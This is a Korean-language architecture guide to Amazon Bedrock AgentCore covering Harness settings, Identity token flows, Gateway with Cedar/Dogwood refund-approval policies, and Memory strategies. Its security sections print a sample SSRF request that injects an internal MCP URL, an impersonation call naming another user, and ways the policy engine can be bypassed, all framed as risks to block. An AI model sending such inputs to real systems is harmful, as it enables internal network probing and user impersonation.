- **`after_invocation`:** 호출과 스트리밍 응답이 모두 끝난 뒤 `stopReason`과 토큰 사용량을 받아 감사 기록·메트릭 집계·후속 워크플로를 트리거합니다(응답 전송이 끝난 뒤 실행되므로 최종 답변을 사전 마스킹하거나 회수할 수는 없습니다).

도구 실행 단계는 아래 두 경로로 나뉘며, 양쪽 모두 `before_tool_call`과 `after_tool_call` 훅을 거칩니다.

- 경로 A(관리형·외부 도구): 내장 도구, Gateway, 원격 MCP, Browser, Code Interpreter, Connections는 Harness가 직접 실행하고 결과를 모델 루프로 돌려보냅니다.
- 경로 B(`inline_function` 사람 승인): 클라이언트 UI에서 사람의 확인을 받아야 할 때 씁니다.
  1. 1턴(`InvokeHarness`): 모델이 `@approve_refund_ui` 호출을 결정하면 `before_tool_call`이 실행된 뒤 Harness가 `stopReason: tool_use`와 도구 인자(`orderId`)를 스트림으로 내보내고 실행을 일시 정지합니다.
  2. 2턴(`InvokeHarness` 재개): 클라이언트 웹 앱이 담당자 승인 모달을 띄워 확인을 받은 뒤, 같은 `runtimeSessionId`로 승인 결과를 담은 `toolResult` 블록을 보냅니다. Harness는 `after_tool_call` 훅을 거쳐 모델 루프를 이어 갑니다. 호출자가 임의로 `toolUse` 블록을 끼워 보내는 위조 요청은 Harness 서버가 거부합니다([Harness 보안](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-security.html)).

여기서 중요한 아키텍처 구분 하나를 미리 정리합니다. 경로 B의 `inline_function`은 **클라이언트 UI 승인**이므로 Gateway를 지나지 않으며, 뒤에서 다룰 Gateway Dogwood 시간 정책(`when temporal`)의 이력에 기록되지 않습니다. 인프라 차원에서 "승인 기록 없이 환불 API 실행 불가"를 강제해야 한다면 승인 동작 자체를 Gateway 뒤 도구(`RefundTool___approve_refund`)로 노출하고, `inline_function`은 사용자 확인 UX 용도로만 구분해 써야 합니다.

### 기본값 고정 설정과 4가지 보안 경계

Harness를 프로덕션에 올릴 때 기본값을 비워 두면 생성 경로에 따라 모델과 문맥 정리 전략이 달라집니다. 예를 들어 `agentcore harness create`와 API 기본값은 `global.anthropic.claude-opus-5`와 `summarization`이지만, `agentcore add harness` CLI 템플릿은 `global.anthropic.claude-sonnet-5-5`와 `sliding_window`를 씁니다. 두 문맥 정리 전략은 장단점이 분명하므로 업무 성격에 맞춰 직접 선택해야 합니다.

- **`sliding_window` (`messagesCount: 30`):** 시스템 프롬프트와 최근 N개 메시지만 도구 호출·결과 쌍이 깨지지 않게 유지하고 오래된 턴을 결정론적으로 버립니다. 추가 LLM 호출 비용과 지연이 없고 최근 주문 번호(`#35476`) 같은 정확한 식별자를 훼손하지 않으므로, 장기 맥락을 AgentCore Memory에 맡기는 `order_support` 같은 트랜잭션형 에이전트에 유리합니다.
- **`summarization`:** 대화가 길어지면 LLM을 호출해 오래된 턴을 요약문으로 압축합니다. 수 시간에 걸친 분석·리서치의 큰 줄기를 유지할 수 있지만 요약용 토큰·지연이 추가되고, 프롬프트 앞부분이 변형돼 프롬프트 캐시 적중률이 떨어지며 정확한 수치나 ID가 뭉뚱그려질 수 있습니다.

기본 반복 한도(`maxIterations=75`)와 타임아웃(`timeoutSeconds=3600`)도 넓게 열려 있습니다. 또한 `allowedTools`를 비우거나 `["*"]`로 두면 `shell`·`write`·`edit`가 모두 열리고 내장 도구 정의만으로 요청마다 입력 토큰 약 3,000개가 추가됩니다([도구](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-tools.html)). 아래처럼 모델·도구·문맥·한도를 명시해 고정해야 합니다.

```python
import boto3

control = boto3.client("bedrock-agentcore-control", region_name="ap-northeast-2")
control.create_harness(
    harnessName="order_support",
    executionRoleArn="arn:aws:iam::123456789012:role/OrderSupportHarnessRole",
    # 서울 인리전 추론 고정이 필요하면 global. 대신 서울 처리 모델 ID를 지정
    model={"bedrockModelConfig": {"modelId": "global.anthropic.claude-sonnet-5-5"}},
    systemPrompt=[{"text": "You help support staff look up and summarize refunds."}],
    tools=[
        {"type": "agentcore_gateway", "name": "refunds",
         "config": {"agentCoreGateway": {"gatewayArn": GATEWAY_ARN}}},
        {"type": "inline_function", "name": "approve_refund_ui",
         "config": {"inlineFunction": {
             "description": "Ask the operator in the UI to confirm a refund request.",
             "inputSchema": {"type": "object",
                             "properties": {"orderId": {"type": "string"}},
                             "required": ["orderId"]}}}},
    ],
    allowedTools=["read", "@refunds", "@approve_refund_ui"],
    truncation={"strategy": "sliding_window",
                "config": {"slidingWindow": {"messagesCount": 30}}},
    maxIterations=30,
    timeoutSeconds=900,
)
```

Harness 운영 보안에서 놓치기 쉬운 경계는 네 가지입니다.

- `shell` API 우회 차단: `allowedTools`는 모델이 부르는 도구만 제한하고 별도 셸 API(`InvokeAgentRuntimeCommand`)는 막지 못하므로 실행 역할·호출자 IAM에서 따로 제외해야 합니다.
- 요청 재정의 필드 필터링: `InvokeHarness`는 테스트·유연성을 위해 호출 시점 재정의 필드를 허용하며 스키마 형식만 검사합니다. 앱이 외부 요청 JSON을 그대로 넘기면 공격자가 `"tools": [{"type": "mcp", "url": "http://internal-admin/"}]` 같은 입력을 보내 사설 VPC 내부 엔드포인트를 탐색(SSRF)할 수 있습니다. 비신뢰 호출자 입력에서 `model`(`additionalParams`·`modelId`·`apiBase`), `skills`(임의 S3·Git 경로), `tools` 세 필드는 반드시 앱 계층이 제거하거나 허용 목록으로 검증해야 합니다.
- JWT 전용 사용자 신원 전파: AWS IAM 요청 서명인 SigV4 호출에서는 사용자 신원이 하위 도구로 전파되지 않으므로, 사용자별 OAuth와 대리 토큰 교환(OBO, On-Behalf-Of)은 JWT 인바운드 인증에서만 성립합니다.
- Memory 수명 분리: `memory` 필드를 비우면 관리형 Memory가 자동 생성돼 `DeleteHarness` 시 함께 삭제됩니다([Harness 메모리](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-memory.html)). 장기 운영 에이전트라면 별도 Memory ARN을 만들어 연결합니다.

추후 커스텀 루프가 필요해지면 `agentcore export harness`로 Strands 기반 Runtime 프로젝트로 내보낼 수 있습니다([코드로 내보내기](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-export.html)). 다만 Gateway·Browser·Code Interpreter·AWS 스킬·관리형 Memory는 수작업 재연결 목록(`EXPORT_NOTES.md`)으로 남고 경로(path) 스킬을 쓴 Harness는 내보내기가 거부되므로 초기 선택 시 이식성 범위도 함께 따져 보아야 합니다.

## Identity: WAT 이중 바인딩과 3LO·IAM 격리 경계

`order_support`가 직원을 대신해 사내 환불 API나 Google Drive 문서를 읽을 때 공용 API 키를 박아 두면 모든 직원이 남의 문서를 보게 됩니다. AgentCore Identity는 인바운드 인증(누가 에이전트를 불렀는가)과 아웃바운드 인증(확인된 `에이전트 × 사용자` 조합의 외부 토큰을 꺼내는 토큰 볼트) 두 단계로 이 문제를 풉니다([Identity 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/identity.html)).

### 왜 JWT를 받은 뒤 WAT로 한 번 더 감싸는가

인바운드 JWT가 들어오면 Runtime이 서명과 만료를 검증한 뒤 `iss`·`sub`와 에이전트의 워크로드 신원을 하나로 묶어 AWS가 서명한 불투명 토큰인 WAT(Workload Access Token)를 발급해 요청 헤더로 넘깁니다([WAT](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/get-workload-access-token.html)).

중간 토큰을 한 번 더 두는 이유는 위조 차단과 교차 에이전트 격리입니다. 첫째, Runtime이나 Gateway에 연결된 워크로드 신원은 에이전트 코드가 직접 WAT를 찍어 내려 하면 오류로 막히므로 실행 역할만 탈취해도 다른 직원의 WAT를 위조할 수 없습니다. 둘째, 토큰 볼트가 `에이전트 신원 + 사용자 신원` 쌍으로 토큰을 보관하므로 다른 에이전트가 같은 사용자의 외부 토큰을 가로채 재사용할 수 없습니다.

<a href="/assets/images/agentcore-identity-flow.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: 사용자 JWT에서 WAT를 거쳐 아웃바운드 OAuth 토큰을 받는 흐름">
  <img src="/assets/images/agentcore-identity-flow.png" alt="사용자 JWT에서 아웃바운드 OAuth 토큰까지의 흐름. Runtime이 JWT를 검증해 WAT를 발급하면 SDK 데코레이터가 GetResourceOauth2Token을 호출한다. IAM이 워크로드 신원과 제공자 ARN 조합을 검사한 뒤 토큰 볼트가 토큰을 돌려주고, 없으면 authorizationUrl을 전달해 5초 간격으로 최대 600초 폴링하며 사용자 동의와 CompleteResourceTokenAuth 완료를 기다린다." />
</a>

### M2M · OBO · 3LO 선택 기준과 3LO 피싱 차단 흐름

에이전트 코드는 `@requires_access_token`(OAuth2), `@requires_api_key`(API 키), `@requires_iam_access_token`(외부 웹 신원 JWT를 AWS STS 임시 자격으로 연합 교환할 때 사용) 데코레이터로 자격 증명을 받습니다. 세 가지 OAuth 흐름의 선택 기준과 실제 토큰 교환 시퀀스를 `order_support` 예제로 비교하면 차이가 선명해집니다.

| `auth_flow` | OAuth 방식 | 언제 고르는가 | 전제 조건 |
|---|---|---|---|
| `M2M` | 클라이언트 자격 증명(2-Legged OAuth, 2LO) | 사용자 개입 없는 서버 간·배치 권한 호출 | 서비스 계정 자격 증명 |
| `ON_BEHALF_OF_TOKEN_EXCHANGE` | OBO(On-Behalf-Of) 토큰 교환([OBO](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/on-behalf-of-token-exchange.html)) | 사내 SSO 환경에서 추가 동의 없이 하위 서비스 토큰 발급 | JWT 인바운드 필수(SigV4 불가), IdP 토큰 교환 지원 |
| `USER_FEDERATION` | 인가 코드 그랜트(3-Legged OAuth, 3LO) | Google Drive·Slack 등 외부 SaaS에 사용자의 명시적 동의 필요 | 앱 HTTPS 콜백(세션 바인딩) 또는 JWT Gateway Consent Portal |

실제 네트워크 상에서 세 흐름은 완전히 다르게 움직입니다.

1. **`M2M` (2LO — 예: 사내 공용 재고 API 조회):** 에이전트가 WAT를 보내면 Identity가 볼트에 보관한 `client_id`·`client_secret`으로 대상 IdP의 `/token` 엔드포인트에 `grant_type=client_credentials` 요청을 보내 서비스 토큰을 캐시·반환합니다. 단순 Secrets Manager 조회와 달리 토큰 자동 갱신·캐싱을 플랫폼이 맡고 클라이언트 비밀값이 에이전트 메모리에 절대 노출되지 않습니다.
2. **`OBO` (RFC 8693 토큰 교환 — 예: 사내 Okta·Entra SSO 환불 API 호출):** ① 직원 Alice가 웹 앱에 로그인해 `JWT-A`(`aud=order_support`, `sub=alice`)를 받습니다. ② Runtime이 `JWT-A`를 검증해 `(order_support, alice)` WAT를 발급합니다. ③ 에이전트가 Identity에 `RefundAPI` 토큰을 요청하면, ④ Identity가 사내 IdP `/token`에 `JWT-A`와 에이전트 자격으로 `grant_type=urn:ietf:params:oauth:grant-type:token-exchange`를 호출합니다. ⑤ IdP가 위임 정책을 확인하고 범위가 좁혀진 `JWT-B`(`aud=refund_api`, `sub=alice`)를 즉시 발급합니다. **브라우저 동의 팝업이 전혀 뜨지 않는 이유**입니다. 반대로 SigV4 호출에는 IdP에 제시할 인바운드 사용자 `JWT-A` 자체가 없으므로 OBO가 성립하지 않습니다.
3. **`3LO` (`USER_FEDERATION` — 예: 외부 Google Drive 접근)와 세션 바인딩 피싱 차단:** 직원 A가 `order_support`에서 받은 Google Drive 인가 URL을 실수로 메신저에 붙여 넣어 직원 B가 클릭해 동의하면, 세션 바인딩이 없을 때 직원 A의 에이전트가 직원 B의 Google Drive 토큰을 물려받는 교차 사용자 피싱이 성립합니다([세션 바인딩](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/oauth2-authorization-url-session-binding.html)). AgentCore Identity는 이를 6단계로 차단합니다. ① SDK가 `GetResourceOauth2Token`을 호출해 캐시가 없으면 Identity가 `authorizationUrl`과 `sessionUri`를 돌려줍니다. ② 에이전트는 `authorizationUrl`을 Alice 브라우저로 스트리밍하고 `sessionUri`를 5초마다(최대 600초) 폴링합니다. ③ Alice가 Google 화면에서 동의하면, ④ Google이 Identity를 거쳐 앱의 등록된 HTTPS 콜백(`/oauth/callback`)으로 리디렉션합니다. ⑤ 앱 서버가 **"현재 로그인한 세션 쿠키 사용자 == 인가를 시작한 Alice"**를 대조해 Bob의 클릭을 거부하고, 일치할 때만 `CompleteResourceTokenAuth`를 호출합니다. ⑥ 그제야 Identity가 토큰을 `(order_support, alice)` 아래 저장하고 폴링 중이던 SDK에 `access_token`을 넘깁니다.

```python
from bedrock_agentcore.identity.auth import requires_access_token

@requires_access_token(
    provider_name="google-drive-provider",
    scopes=["https://www.googleapis.com/auth/drive.metadata.readonly"],
    auth_flow="USER_FEDERATION",
    on_auth_url=lambda url: stream_to_caller({"type": "authorization_required",
                                              "authorization_url": url}),
    callback_url="https://order-support.internal/oauth/callback",
)
async def list_refund_docs(*, access_token: str):
    ...
```

### 반드시 잠가야 할 두 가지 IAM 경계

토큰 볼트는 `에이전트 + 사용자` 조합을 격리하지만, **같은 AWS 계정 안에서 어느 에이전트가 어느 자격 증명 제공자를 호출할 수 있는지는 플랫폼이 자동으로 묶지 않습니다**([제공자 접근 범위](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/scope-credential-provider-access.html)). 실행 역할에 `GetResourceOauth2Token`을 `*`로 열어 두면 `order_support`가 재무 팀용 제공자까지 호출할 수 있으므로 아래처럼 워크로드 신원과 제공자 ARN을 명시해야 합니다.

```json
{
  "Effect": "Allow",
  "Action": ["bedrock-agentcore:GetResourceOauth2Token"],
  "Resource": [
    "arn:aws:bedrock-agentcore:ap-northeast-2:<account_id>:workload-identity-directory/default",
    "arn:aws:bedrock-agentcore:ap-northeast-2:<account_id>:workload-identity-directory/default/workload-identity/order_support",
    "arn:aws:bedrock-agentcore:ap-northeast-2:<account_id>:token-vault/default",
    "arn:aws:bedrock-agentcore:ap-northeast-2:<account_id>:token-vault/default/oauth2credentialprovider/google-drive-provider"
  ]
}
```

둘째, SigV4 호출에서 문자열 헤더로 사용자를 넘기는 `GetWorkloadAccessTokenForUserId`와 `InvokeAgentRuntimeForUser` 경로는 플랫폼이 사용자 ID 서명을 검증하지 않습니다. 침해된 호출자가 `GetWorkloadAccessTokenForUserId(userId="cfo@corp.com")`를 넘겨 다른 직원을 사칭할 수 있으므로 JWT 인바운드를 쓰는 환경이라면 이 두 액션을 명시적으로 Deny해야 합니다.

AWS 서비스 내부 호출 감사 로그에서 에이전트와 원래 사용자를 구분해야 한다면 V2·Instances 프리뷰인 IAM 에이전트·워크로드 신원(`aws:OriginIdentity/Subject` 및 CloudTrail `userIdentity.onBehalfOf`)을 검토합니다([에이전트·워크로드 신원](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-agent-workload-identity.html)).

## Gateway 가상화와 Policy(Cedar·Dogwood)의 결정론적 인가

에이전트에 Lambda, 사내 REST API, 외부 MCP 서버가 늘어날수록 인증·재시도·권한 분기가 에이전트 코드 안에 뒤엉킵니다. Gateway는 이 백엔드들을 가상 MCP·HTTP 엔드포인트 하나로 묶고, Policy는 그 출입구를 지나는 호출마다 Dogwood·Cedar 정책으로 허용 여부를 결정론적으로 판정합니다.

<a href="/assets/images/agentcore-gateway-flow.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: Gateway를 지나는 도구 호출의 순서와 인터셉터 우회 경로">
  <img src="/assets/images/agentcore-gateway-flow.png" alt="Gateway 도구 호출 순서. 에이전트 요청이 인바운드 인증, REQUEST 인터셉터, Dogwood·Cedar 정책 엔진, 프로토콜 변환과 아웃바운드 인증을 거쳐 MCP·HTTP·추론 타깃에 닿고, 응답은 RESPONSE 인터셉터를 지나 돌아온다. REQUEST 인터셉터가 transformedGatewayResponse를 반환하면 정책 엔진과 타깃 호출을 건너뛴다." />
</a>

### MCP 투영(Projection) 원리와 인터셉터·우회 경로 주의점

Gateway의 핵심 가치는 프로토콜 투영입니다. Lambda 함수 스키마, API Gateway REST 스테이지, OpenAPI 명세, AWS 서비스 모델 언어인 Smithy 명세, 원격 MCP 서버, 내장 커넥터를 모두 `${target_name}___${tool_name}` 이름 규칙(삼중 밑줄로 타깃 간 이름 충돌 방지)의 단일 가상 MCP 서버(`tools/list`, `tools/call`)로 통합합니다([지원 타깃](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-supported-targets.html)). 실제 호출 1건은 다섯 단계로 변환됩니다.

1. 에이전트가 MCP JSON-RPC로 `tools/call {"name": "RefundTool___get_refunds", "arguments": {"orderId": "35476"}}`을 보냅니다.
2. Gateway가 접두사 `RefundTool`을 분리하고 `REQUEST` 인터셉터를 실행합니다.
3. 정책 엔진이 `action == "RefundTool___get_refunds"` 기준으로 Cedar·Dogwood 허용 여부를 판정합니다.
4. Gateway가 등록된 OpenAPI 명세에 따라 이를 `GET https://refund.internal/v1/refunds/35476` 요청으로 번역하고 OBO 토큰을 붙여 호출합니다.
5. 백엔드 응답이 `RESPONSE` 인터셉터를 지나 다시 MCP JSON-RPC 결과로 에이전트에 돌아옵니다.

도구가 수백 개로 늘어나면 전부 프롬프트에 넣을 수 없으므로 2단계 시맨틱 검색 메타 도구(`x_amz_bedrock_agentcore_search`)를 씁니다. 에이전트가 자연어 질의로 검색 도구를 먼저 불러 상위 K개 도구 스키마만 받아 온 뒤 필요한 도구를 호출하는 구조입니다. 다만 `tools/call`은 최대 2,000 TPS인 반면 시맨틱 검색은 분당 25건 고정 한도이므로 고QPS 트래픽에서 매 턴 호출하지 않도록 캐시하거나 도메인별로 Gateway를 나누어야 합니다([시맨틱 검색](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-using-mcp-semantic-search.html)). HTTP 타깃(Runtime 에이전트·A2A·패스스루)과 추론 타깃(Bedrock·OpenAI·Anthropic 라우팅)도 같은 관문에 통합됩니다.

아웃바운드 인증은 대상 백엔드의 신뢰 모델에 따라 골라 씁니다([아웃바운드 인증](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-outbound-auth.html)).
- **서비스 역할 IAM vs FAS IAM:** 서비스 역할은 하류 AWS 서비스가 Gateway의 단일 고정 역할만 보므로 혼동된 대리인 위험이 따르지만, **FAS(Forward Access Sessions) 기반 IAM**은 원래 호출자의 IAM 세션을 그대로 넘겨 하류 서비스가 호출자 본인의 IAM 정책을 평가하게 합니다.
- **OAuth(2LO·3LO·토큰 교환)와 API 키:** 사내 SSO나 외부 SaaS 백엔드에 연결합니다.
- **JWT-SVID(SPIFFE Verifiable Identity Document, 프리뷰):** 정적 API 키나 장기 시크릿 없이 EKS·온프레미스 백엔드가 JWKS 공개 키로 검증할 수 있는 단기 암호화 워크로드 JWT를 발급합니다.

인터셉터와 우회 경로에서 운영 시 꼭 챙길 경계는 세 가지입니다.

- 인터셉터 용도와 단락 감사: 정상적으로는 `REQUEST` 인터셉터에서 검증된 테넌트·사용자 헤더 주입과 인자 정규화를, `RESPONSE` 인터셉터에서 PII 마스킹과 비대한 JSON 응답 축소(토큰 절감)를 수행합니다. 단, `REQUEST` 인터셉터 Lambda가 `transformedGatewayResponse`를 직접 돌려주면 정책 엔진과 타깃 호출을 모두 건너뛰므로([인터셉터](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-interceptors.html)) 인터셉터 코드는 정책 파일과 같은 수준으로 코드 리뷰와 권한 통제를 받아야 합니다.
- Runtime 직접 호출 차단: Runtime을 Gateway 뒤 HTTP 타깃으로 묶었다면 Runtime이 지정된 Gateway의 호출만 허용하도록 잠가 직접 호출 우회를 막아야 합니다([Runtime 타깃](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-http-runtime.html)).
- 속도 제한의 Fail-Open 특성: 사용자 지정 속도 제한(`CreateGatewayRateLimit`)은 일시 오류 시 호출을 통과(fail open)시키므로 비용·보안 상한의 유일한 방어선으로 삼지 않습니다.

### Cedar·Dogwood 정책 읽는 법과 2-`permit` OR 함정

"시스템 프롬프트에 '1,000달러 이상 환불은 승인 없이 실행하지 마'라고 적어 두면 안 되나?"라는 질문이 자주 나옵니다. 세 방어 계층의 성격을 비교하면 답이 분명합니다.

| 방어 계층 | 평가 방식 | 프롬프트 주입 내성 | 강점과 한계 |
|---|---|---|---|
| 시스템 프롬프트 지시 | 확률적(LLM 판단) | 취약 | 구현은 즉각적이나 문맥 오염 시 우회 가능 |
| 모델 입출력 가드레일 | 분류기·규칙(콘텐츠 검사) | 중간 | 유해 표현·PII 차단에는 강하나 도구 인자 수치·선행 승인 순서 보장은 불가 |
| Gateway Policy (Cedar·Dogwood) | 결정론적(모델 바깥 인가) | 높음 | 기본 거부(`default-deny`)·`forbid` 우선·자동 추론 검증(생성 시점에 서로 모순되거나 도달 불가한 정책, 지나치게 넓은 허용 규칙을 사전 차단) |

Cedar·Dogwood 문법은 네 요소만 읽으면 됩니다. 호출자 JWT `sub` 또는 IAM 주체인 `principal`, Gateway 도구 이름인 `action`, Gateway ARN인 `resource`, 그리고 도구 인자를 담는 `context`입니다([Policy 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy.html)).

Dogwood의 `when temporal` 블록은 모델의 기억이 아니라 **Gateway 이벤트 로그에 선행 도구의 실제 허용 응답이 기록됐는지**를 검사합니다([시간 정책](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-temporal.html)).

가장 흔한 설계 실수는 여러 `permit` 정책을 논리곱(AND)으로 착각하는 버그입니다. Cedar·Dogwood에서 여러 `permit`은 논리합(OR)으로 평가되고, `forbid`가 항상 `permit`을 이깁니다. "1시간 내 승인 기록 존재"와 "금액 1,000달러 미만" 두 조건을 동시에 강제할 때 어떤 차이가 나는지 세 가지 환불 요청으로 비교해 보겠습니다.

| 환불 요청 사례 | 잘못된 설계: `permit(승인)` + `permit(금액<1000)` | 올바른 설계: `permit(when temporal 승인)` + `forbid(금액>=1000)` |
|---|---|---|
| 승인 없음, 500달러 | 허용(버그) — 둘째 `permit`이 통과시킴 | 거부 — `permit` 불충족 |
| 승인 있음, 5,000달러 | 허용(버그) — 첫째 `permit`이 통과시킴 | 거부 — `forbid`가 `permit`을 덮어씀 |
| 승인 있음(30분 전), 500달러 | 허용 | 허용 — 승인 충족 & `forbid` 미해당 |

따라서 Gateway 뒤 환불 승인 도구(`RefundTool___approve_refund`)와 실행 도구(`RefundTool___process_refund`)는 아래 세 정책으로 조합합니다.

```cedar
// 1) 선행 승인 도구 허용 (기본 거부 환경에서 승인 응답 이벤트를 기록하려면 필수)
permit(principal,
  action == AgentCore::Action::"RefundTool___approve_refund",
  resource == AgentCore::Gateway::"<gateway-arn>");

// 2) Dogwood 시간 선후 정책: 같은 주문(orderId)의 승인이 1시간 안에 기록된 경우만 허용
permit(principal,
  action == AgentCore::Action::"RefundTool___process_refund",
  resource == AgentCore::Gateway::"<gateway-arn>")
when temporal {
  formerly within 1h AgentCore::Action::"RefundTool___approve_refund"::response{
    eventResource: resource, input.orderId: context.input.orderId, output.approved: true }
};

// 3) 금액 상한 차단 (forbid가 permit보다 우선해 두 조건의 AND를 강제)
forbid(principal,
  action == AgentCore::Action::"RefundTool___process_refund",
  resource == AgentCore::Gateway::"<gateway-arn>")
when {
  context.input.amount >= 1000
};
```

운영 적용 시에는 반드시 `LOG_ONLY` 모드로 실제 트래픽 판정 로그를 검증한 뒤 `ENFORCE`/`ACTIVE`로 전환합니다([시행 모드](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-enforcement-modes.html)). 실무에서 가장 조심할 IAM 권한은 `bedrock-agentcore:UpdateGateway`입니다. 이 권한만 있으면 `ENFORCE`를 `LOG_ONLY`로 내리거나 정책 엔진을 떼어 낼 수 있으므로 극소수 관리자 역할로 묶어야 합니다.

시간 정책은 매 요청에 `x-amzn-bedrock-agentcore-policy-session-id` 헤더와 Gateway 실행 역할의 `bedrock-agentcore:GetWorkloadAccessToken` 권한이 필요합니다. 1번 호출(`approve_refund`)이 성공할 때 이 세션 ID를 키로 서명된 이벤트가 기록되고, 2번 호출(`process_refund`)의 `when temporal`이 같은 키에서 최근 1시간 이력을 조회합니다. 따라서 두 호출 사이에 헤더를 누락하거나 값을 새로 발급하면 2분 전에 승인을 마쳤더라도 `process_refund`가 거부됩니다. 또한 MCP `prompts`·`resources`는 Policy 평가 대상이 아니고 Runtime HTTP 타깃은 단일 action으로만 평가하므로 에이전트 내부 도구 호출은 별도 MCP Gateway 정책으로 잡아야 합니다.

## Memory 3단계 비동기 파이프라인과 네임스페이스 보안

직원이 *"아까 조회한 #35476 주문, 늘 하던 대로 요약표 형식으로 뽑아 줘"*라고 물었을 때 "아까 조회한 #35476"은 지금 대화의 단기 기억이고 "늘 하던 대로 요약표 형식"은 과거 대화에서 추출해 둔 장기 기억입니다.

AgentCore Memory는 원본 대화를 불변 이벤트(`CreateEvent`)로 쌓는 단기 기억과, 설정된 전략에 따라 백그라운드 LLM이 사실·선호·요약·교훈을 추출하는 장기 기억 두 층으로 움직입니다([메모리 전략](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/memory-strategies.html)).

<a href="/assets/images/agentcore-memory-pipeline.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: AgentCore Memory 단기 이벤트에서 비동기 장기 기억 추출까지의 파이프라인">
  <img src="/assets/images/agentcore-memory-pipeline.png" alt="AgentCore Memory 파이프라인 도식. 1단계 단기 이벤트(conversational, JSON, blob) 또는 IngestData가 들어오면, 전략이 1개 이상 설정된 경우에만 비동기 백그라운드 파이프라인(2단계 Extraction, 3단계 Consolidation, 4단계 Episodic Reflection)이 돈다. 결과는 네임스페이스별 장기 저장소에 기록되고, 다음 턴에서 단기 기억은 get_last_k_turns로 즉시 읽고 장기 기억은 RetrieveMemoryRecords로 시맨틱 검색한다." />
</a>

### 단기 이벤트, 12 KB 과금 바닥, 그리고 3단계 비동기 추출

단기 이벤트는 `actorId`와 `sessionId`로 묶이는 불변 기록이며 `conversational`·`JSON`·단기 전용 `blob` 세 유형을 지원합니다. 단기 이벤트 **수집·조회 과금**에 이벤트당 최소 12 KB 바닥이 적용되므로(저장 용량 과금은 제외) 짧은 메시지마다 저장하지 말고 턴 단위로 묶어 저장해야 합니다.

예를 들어 2 KB 메시지 100만 건 대신 10 KB 턴 20만 건으로 묶으면 수집·조회 과금량이 5분의 1로 줄어듭니다([요금](https://aws.amazon.com/bedrock/agentcore/pricing/)). 단기 저장·분기가 필요 없는 배치 적재라면 `IngestData`로 추출 파이프라인에 바로 넣을 수 있고, 장기 레코드 변경은 선택적으로 Kinesis 스트림으로 내보낼 수 있습니다.

장기 기억은 전략이 하나 이상 설정됐을 때만 백그라운드에서 세 단계를 거칩니다([내장 전략](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/built-in-strategies.html)).

1. 추출(Extraction): 대화형·JSON 이벤트에서 후보 사실·선호·요약을 뽑습니다(`blob`과 `extractionMode="SKIP"`은 제외되며 시맨틱 전략은 `TOOL` 페이로드를 건너뜁니다).
2. 통합(Consolidation): 새 후보를 기존 레코드와 대조해 신규 생성, 중복 병합, 충돌 갱신을 처리합니다. `extractionConfig` 오류가 있어도 `CreateEvent` 자체는 성공하므로 추출 실패는 AWS 서비스가 자동 전달하는 운영 로그(CloudWatch vended logs)에서 감시해야 합니다.
3. 에피소드·성찰(Episodes & Reflection, 에피소드 전략 전용): 단일 세션 안에서 완료된 에피소드를 감지해 XML(`<situation>`, `<intent>`, `<assessment>`, `<justification>`)로 기록하고, 여러 에피소드를 가로질러 재사용할 교훈(reflection)을 합성합니다.

| 내장 전략 | 추출 대상 | 기본 범위 | 실무 쓰임새 |
|---|---|---|---|
| 시맨틱(Semantic) | 개별 사실(JSON) | 액터 단위 | 주문·고객·프로젝트 사실 기억(`TOOL` 결과 제외) |
| 사용자 선호(User Preference) | 말투·형식·취향 | 액터 단위 | "요약표 먼저, 경어체" 같은 개인화 선호 |
| 요약(Summary) | 세션 대화 요약 | 세션 단위 | 긴 상담 세션의 빠른 재진입 맥락 |
| 에피소드(Episodic) | 에피소드(XML) + 교차 성찰 | 단일 세션(에피소드) · 교차 세션(성찰) | 반복 문제 해결 패턴과 성공·실패 교훈 축적 |

네 전략이 실제 대화 한 건에서 무엇을 다르게 뽑는지 `order_support` 시나리오로 나란히 보겠습니다. 직원 Alice가 세션 `S1`에서 VIP 주문 `#35476`의 배송 지연 환불을 처리하며 *"앞으로 환불 리포트는 상단 요약표 먼저, 한국어 경어체로 써 줘"*라고 말했고, 처음에 `approve_refund`를 건너뛰어 Dogwood 정책 거부를 겪은 뒤 승인을 거쳐 환불을 완료했다고 가정합니다.

- **시맨틱 (`/facts/{actorId}/`):** 대화 본문에서 객관적 사실 `"주문 #35476은 VIP 고객의 배송 지연 환불 건"`을 추출합니다. 이때 **시맨틱 전략은 `TOOL` 페이로드를 건너뛰므로**, `get_refunds`가 반환한 JSON(`{"orderId": "35476", "status": "DELAYED"}`) 안에만 있고 어시스턴트가 대화 문장으로 풀어쓰지 않은 사실은 장기 기억에 남지 않습니다.
- **사용자 선호 (`/users/{actorId}/preferences/`):** 지속적인 개인 형식 `"환불 리포트는 상단 요약표 + 한국어 경어체"`를 저장합니다. 만약 기존에 `"영어로 작성"` 레코드가 있었다면 통합(Consolidation) 단계가 중복을 남기지 않고 새 선호로 충돌 갱신(덮어쓰기)합니다.
- **요약 (`/summaries/{actorId}/{sessionId}/`):** 이 세션(`S1`)에 한정된 경과 요약 `"세션 S1에서 주문 #35476 승인 및 환불 완료"`를 남겨 긴 상담을 이어 받을 때 씁니다(교차 세션 선호와 역할이 다릅니다).
